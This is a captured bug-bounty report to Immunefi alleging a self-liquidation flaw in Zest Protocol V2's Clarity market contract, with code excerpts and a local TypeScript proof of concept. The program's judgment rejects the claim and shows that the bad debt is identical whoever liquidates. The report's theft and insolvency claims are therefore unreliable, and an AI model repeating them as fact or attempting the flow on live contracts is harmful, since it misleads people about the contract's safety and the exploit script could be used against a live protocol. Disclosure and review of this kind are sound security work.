# Immunefi Bug Report - Zest Protocol V2

> PDF capture date: 23 May 2026 at 20:31  
> Submission page: `https://bugs.immunefi.com/dashboard/new-submission/99071/review`

## Submission Details

| Field | Value |
| --- | --- |
| Program | Zest Protocol V2 |
| Target | [`SP1A27KFY4XERQCCRCARCYD1CC5N7M6688BSYADJ7.v0-4-market`](https://explorer.hiro.so/txid/SP1A27KFY4XERQCCRCARCYD1CC5N7M6688BSYADJ7.v0-4-market?chain=mainnet) |
| Severity | High |
| Title | Residual self-liquidation in `v0-4-market.liquidate` lets underwater borrowers recover collateral while socializing debt to vault LPs |

### Impacts

- Protocol insolvency
- Direct theft of any user funds, whether at-rest or in-motion, other than unclaimed yield

## Description

### Brief/Intro

`v0-4-market.liquidate` does not prevent a borrower from liquidating their own underwater position. When the borrower is also the liquidator, seized collateral is sent back to the borrower, while any residual debt left after the collateral-capped repayment is socialized to vault LPs. This allows an underwater borrower to keep most of the borrowed assets, recover their collateral, and force lenders to absorb the bad debt.

This report is not claiming the original, previously reported self-liquidation issue as a new vulnerability. The issue reported here is a residual/incomplete-remediation path in `v0-4-market.liquidate`: the current fix only blocks same-block borrow-and-liquidate behavior, but still allows an already-existing underwater borrower to liquidate their own position in a later block. In that path, the borrower receives their collateral back as the liquidator, while the remaining unpaid debt is socialized to vault LPs, causing direct lender loss and potential protocol insolvency.

### Vulnerability Details

The root cause is that `liquidate` sets the liquidator to `contract-caller`, but never checks that the liquidator is different from the borrower.

Affected contract:

`SP1A27KFY4XERQCCRCARCYD1CC5N7M6688BSYADJ7.v0-4-market`

Affected function:

`liquidate`

Relevant logic:

```clarity
(define-public (liquidate
  (borrower principal)
  ...
  (collateral-receiver (optional principal))
  ...)
  (let (
    ...
    (liquidator contract-caller)
    ...
    (last-borrow-block (get last-borrow-block position))
    (same-block-check
      (asserts!
        (not (is-eq last-borrow-block stacks-block-height))
        ERR-LIQUIDATION-BORROW-SAME-BLOCK))
    ...
    (asserts! (is-eq contract-caller tx-sender) ERR-AUTHORIZATION)
    ...
    (actual-receiver (match collateral-receiver recv recv liquidator))
    ...
  ))
```

The same-block check only prevents liquidation in the exact block where the user last borrowed. It does not prevent an existing borrower from waiting until a later block or later price update and then liquidating themselves.

The receiver logic also defaults the collateral receiver to the liquidator:

```clarity
(actual-receiver (match collateral-receiver recv recv liquidator))
```

Therefore, when `borrower == contract-caller`, the borrower becomes the liquidator and receives the seized collateral back. If all collateral is removed and debt remains, the market socializes the remaining debt:

```clarity
(if no-collateral-left
  (let ((fresh-debt-list ...))
    (if (> (len fresh-debt-list) u0)
      (let ((socialization-result
        (fold socialize-debt-asset fresh-debt-list {
          borrower: borrower,
          success: true
        })))
        ...
        true)
      false))
  false)
```

Attack path:

1. Borrower deposits collateral.
2. Borrower borrows up to the allowed limit.
3. The collateral price later falls, making the position liquidatable.
4. Borrower calls `liquidate` against their own account.
5. The market repays only the amount covered by the available collateral value.
6. The collateral is transferred back to the borrower because the borrower is also the liquidator.
7. The remaining debt is socialized to vault LPs.
8. The borrower keeps the residual borrowed funds and recovers their collateral.

This is not blocked by the current protections because:

- `borrower == liquidator` is never rejected.
- `contract-caller == tx-sender` is satisfied by the borrower.
- The same-block guard only checks the borrow block.
- The collateral receiver defaults to the liquidator.
- Bad debt socialization is triggered after the borrower's collateral is removed.

### Impact Details

This issue causes direct loss to vault LPs because the borrower can convert an underwater position into socialized bad debt while recovering the collateral that should have compensated liquidators/lenders.

In the PoC scenario:

- Alice deposits `1 sBTC` as collateral.
- Alice borrows `42,000 USDC`.
- BTC price drops from `$60,000` to `$10,000`, making Alice's position liquidatable.
- Alice self-liquidates.
- Alice repays only `9,090.909090 USDC`.
- Alice receives the full `1 sBTC` collateral back.
- The remaining `32,909.090910 USDC` debt is socialized to the USDC vault.
- Alice's market debt is cleared.

The economic result is that Alice keeps approximately `32,909 USDC` of borrowed funds after repayment and also recovers the original `1 sBTC` collateral. That loss is pushed onto vault LPs through bad debt socialization.

This maps directly to the selected impact **Direct theft of user funds**, because LP-owned vault value is written down to cover the borrower's unpaid debt.

It also maps to **Protocol insolvency**. The exploit is not limited to the small PoC values; it scales with the size of liquidatable debt and vault liquidity. If one or more large borrowers use this path after a collateral price decline, the affected vault can be forced to socialize large residual debts. That reduces LP redeemable value and can leave the vault unable to fully honor withdrawals at expected value. In a severe market move, repeated use across multiple underwater positions could materially impair vault solvency.

### References

Affected mainnet contract:

[`SP1A27KFY4XERQCCRCARCYD1CC5N7M6688BSYADJ7.v0-4-market`](https://explorer.hiro.so/txid/SP1A27KFY4XERQCCRCARCYD1CC5N7M6688BSYADJ7.v0-4-market?chain=mainnet)

Affected function:

`v0-4-market.liquidate`

## Proof of Concept

A full runnable PoC repository is available here:

[`https://github.com/dumebi042/zest-v2-self-liquidation-poc`](https://github.com/dumebi042/zest-v2-self-liquidation-poc)

This PoC is a local exploit reproduction for the Zest V2 Stacks/Clarity contracts. It does not interact with Stacks mainnet or any public testnet.

Because the affected contracts are Clarity contracts on Stacks, Hardhat/Foundry EVM mainnet forking is not applicable in the same way it is for Solidity contracts. The PoC instead uses the project-provided Clarinet/Clarigen local execution environment to deploy the in-scope contracts locally and execute the exploit flow end-to-end.

This is not a unit test of an isolated function. It is an end-to-end local exploit reproduction that deploys the protocol locally, creates vault liquidity, opens a borrow position, changes oracle price locally, executes the self-liquidation, and verifies the resulting collateral recovery and bad debt socialization.

### Dependencies

- Node.js
- npm
- The dependencies listed in `local-testing/package.json`

Install command:

```bash
npm install --legacy-peer-deps
```

### Setup

```bash
git clone https://github.com/dumebi042/zest-v2-self-liquidation-poc.git
cd zest-v2-self-liquidation-poc/local-testing
npm install --legacy-peer-deps
```

### Run

```bash
npm run poc:self-liquidation
```

### Expected Output

```text
Test Files  1 passed (1)
Tests       2 passed (2)
```

### PoC Code

File: `local-testing/tests/security/audit-self-liquidation.test.ts`

```typescript
import { describe, expect, it, beforeEach } from "vitest";
import { txOk, rov } from "@clarigen/test";
import { ASSET_IDS } from "../assetConfig";
import {
  initializeProtocol,
  contracts,
  deployer,
  alice,
  bob,
  executeDaoProposal,
  proposalCreateMultipleEgroups,
} from "../setup/helpers";
import {
  init_pyth,
  set_initial_price,
  set_price,
  PythFeedIds,
  scalePriceForPyth,
} from "../setup/helpers/pyth-helpers";

const market = contracts.market;
const marketVault = contracts.marketVault;
const vaultUsdc = contracts.vaultUsdc;
const sbtcToken = contracts.sbtc;
const usdcToken = contracts.usdc;

describe("audit: self-liquidation bad debt extraction", () => {
  beforeEach(async () => {
    initializeProtocol();

    init_pyth(deployer);
    executeDaoProposal(contracts.proposalSetPriceStaleness);
    await set_initial_price(PythFeedIds.BTC, scalePriceForPyth(60000, -8), deployer);
    await set_initial_price(PythFeedIds.USDC, scalePriceForPyth(1, -8), deployer);

    txOk(sbtcToken.mint(100000000n, alice), deployer);
    txOk(usdcToken.mint(1000000000000n, bob), deployer);
    txOk(vaultUsdc.deposit(500000000000n, 0n, bob), bob);

    executeDaoProposal(proposalCreateMultipleEgroups);
  });

  it("lets an underwater borrower liquidate themselves, keep collateral, and socialize remaining debt", async () => {
    txOk(market.collateralAdd(sbtcToken.identifier, 100000000n, null), alice);
    txOk(market.borrow(usdcToken.identifier, 42000000000n, null, null), alice);

    const alicePosition = rov(marketVault.resolve(alice));
    expect(rov(marketVault.getCollateral(alicePosition.id, ASSET_IDS.sbtc))).toBe(100000000n);

    await set_price(PythFeedIds.BTC, scalePriceForPyth(10000, -8), -8, deployer);

    const aliceSbtcWalletBefore = rov(sbtcToken.getBalance(alice)).value!;
    const aliceUsdcWalletBefore = rov(usdcToken.getBalance(alice)).value!;
    const debtBefore = rov(marketVault.debtScaled(alicePosition.id, ASSET_IDS.usdc));

    const result = txOk(
      market.liquidate(
        alice,
        sbtcToken.identifier,
        usdcToken.identifier,
        42000000000n,
        0n,
        alice,
        null
      ),
      alice
    );

    const aliceSbtcWalletAfter = rov(sbtcToken.getBalance(alice)).value!;
    const aliceUsdcWalletAfter = rov(usdcToken.getBalance(alice)).value!;
    const debtAfter = rov(marketVault.debtScaled(alicePosition.id, ASSET_IDS.usdc));

    expect(result.value.collateral).toBe(100000000n);
    expect(aliceSbtcWalletBefore).toBe(0n);
    expect(aliceSbtcWalletAfter).toBe(100000000n);
    expect(aliceUsdcWalletBefore - aliceUsdcWalletAfter).toBeLessThan(10000000000n);
    expect(debtBefore).toBeGreaterThan(0n);
    expect(debtAfter).toBe(0n);
    expect(aliceUsdcWalletAfter).toBeGreaterThan(32000000000n);
  });

  it("does not require an explicit collateral receiver because self-liquidator is the default receiver", async () => {
    txOk(market.collateralAdd(sbtcToken.identifier, 100000000n, null), alice);
    txOk(market.borrow(usdcToken.identifier, 42000000000n, null, null), alice);

    const alicePosition = rov(marketVault.resolve(alice));
    await set_price(PythFeedIds.BTC, scalePriceForPyth(10000, -8), -8, deployer);

    const aliceSbtcWalletBefore = rov(sbtcToken.getBalance(alice)).value!;
    const aliceUsdcWalletBefore = rov(usdcToken.getBalance(alice)).value!;

    const result = txOk(
      market.liquidate(
        alice,
        sbtcToken.identifier,
        usdcToken.identifier,
        42000000000n,
        0n,
        null,
        null
      ),
      alice
    );

    const aliceSbtcWalletAfter = rov(sbtcToken.getBalance(alice)).value!;
    const aliceUsdcWalletAfter = rov(usdcToken.getBalance(alice)).value!;
    const debtAfter = rov(marketVault.debtScaled(alicePosition.id, ASSET_IDS.usdc));

    expect(result.value.debt).toBe(9090909090n);
    expect(result.value.collateral).toBe(100000000n);
    expect(aliceSbtcWalletBefore).toBe(0n);
    expect(aliceSbtcWalletAfter).toBe(100000000n);
    expect(aliceUsdcWalletBefore - aliceUsdcWalletAfter).toBe(9090909090n);
    expect(debtAfter).toBe(0n);
  });
});
```

### Exploit Flow

1. The protocol is initialized locally.
2. BTC price is set to `$60,000`.
3. USDC price is set to `$1`.
4. Alice receives `1 sBTC`.
5. Bob deposits `500,000 USDC` into the USDC vault as LP liquidity.
6. Alice deposits `1 sBTC` as collateral.
7. Alice borrows `42,000 USDC`.
8. BTC price is moved down to `$10,000`, making Alice's position liquidatable.
9. Alice calls `liquidate` against her own account.
10. The liquidation succeeds.
11. Alice receives the full `1 sBTC` collateral back.
12. Alice repays only `9,090.909090 USDC`.
13. Alice's remaining `32,909.090910 USDC` debt is socialized to the USDC vault.
14. Alice's debt is cleared.

### Expected Result

The liquidation should revert because a borrower should not be able to liquidate their own position, receive their own seized collateral, and force LPs to absorb unpaid debt.

### Actual Result

The liquidation succeeds. Alice recovers the full `1 sBTC` collateral, repays only `9,090.909090 USDC`, keeps more than `32,000 USDC` of borrowed funds, and the remaining debt is socialized to the USDC vault.

The PoC also includes a second reproduction showing that Alice does not need to explicitly pass herself as `collateral-receiver`. Passing `none` still returns collateral to Alice because `liquidate` defaults the receiver to `liquidator`, and `liquidator` is `contract-caller`.

## Attachments

No attachments.**

# Judgment:
zesttech (Zest Protocol V2)
All Participants
May 24, 2026 at 2:50 am

This report misunderstands how liquidation works at the most basic level, and the conclusion collapses the moment you compare it to the obvious baseline the report never bothered to consider.

The claim is that a borrower self-liquidating "socializes debt to LPs." The socialized amount is debt minus collateral value. It has nothing to do with who calls liquidate. A third party liquidating the exact same position repays the exact same 9,090 USDC, seizes the exact same 1 sBTC, and socializes the exact same 32,909 USDC. The LP loss is identical. You did not test that baseline, because if you had, this report would not exist.

Your own PoC disproves your own thesis. It shows Alice's USDC wallet dropping by exactly 9,090, the amount she repaid. She pays the repayment out of her own funds, like any liquidator. She is not getting collateral for free and she is not draining the vault. The vault is written down by 32,909 because her position held 42,000 of debt against 10,000 of collateral once BTC fell to 10,000. That position was underwater, and therefore bad debt, the instant the price moved, before any liquidation happened at all.

The only thing self-liquidation changes is who pockets the liquidation bonus, roughly 910 USD, the spread between collateral seized and debt repaid. In a third-party liquidation that spread goes to the liquidator. Here it stays with the borrower. It comes out of the collateral, not out of LP funds, and it is the same magnitude either way. That is the entire "impact" you have found. A borrower keeping their own liquidation incentive.

"Alice keeps approximately 32,909 USDC of borrowed funds" is not an exploit, it is the definition of an underwater position. Every underwater borrower keeps borrowed value above their collateral. Bad-debt socialization is the designed mechanism that handles this, and it fires identically no matter who triggers the liquidation. Reporting it as theft is reporting the protocol functioning exactly as intended.

The same-block guard you brand an "incomplete fix" has nothing to do with any of this. It blocks borrowing and liquidating in the same block, the oracle-frontrunning pattern. Later-block liquidation of a genuinely underwater position is not an attack, it is the desired outcome. The position is liquidatable only because its LTV crossed the liquidation threshold from a real price drop. Blocking the borrower from clearing it would save zero LP value and would simply leave a bad position rotting until a third party takes the same collateral and triggers the same write-down.

There is no theft, no incremental lender loss, and no insolvency path here beyond ordinary price-driven bad debt. The report dresses up standard, designed liquidation behavior as a vulnerability by omitting the single comparison that would have shown there is nothing here.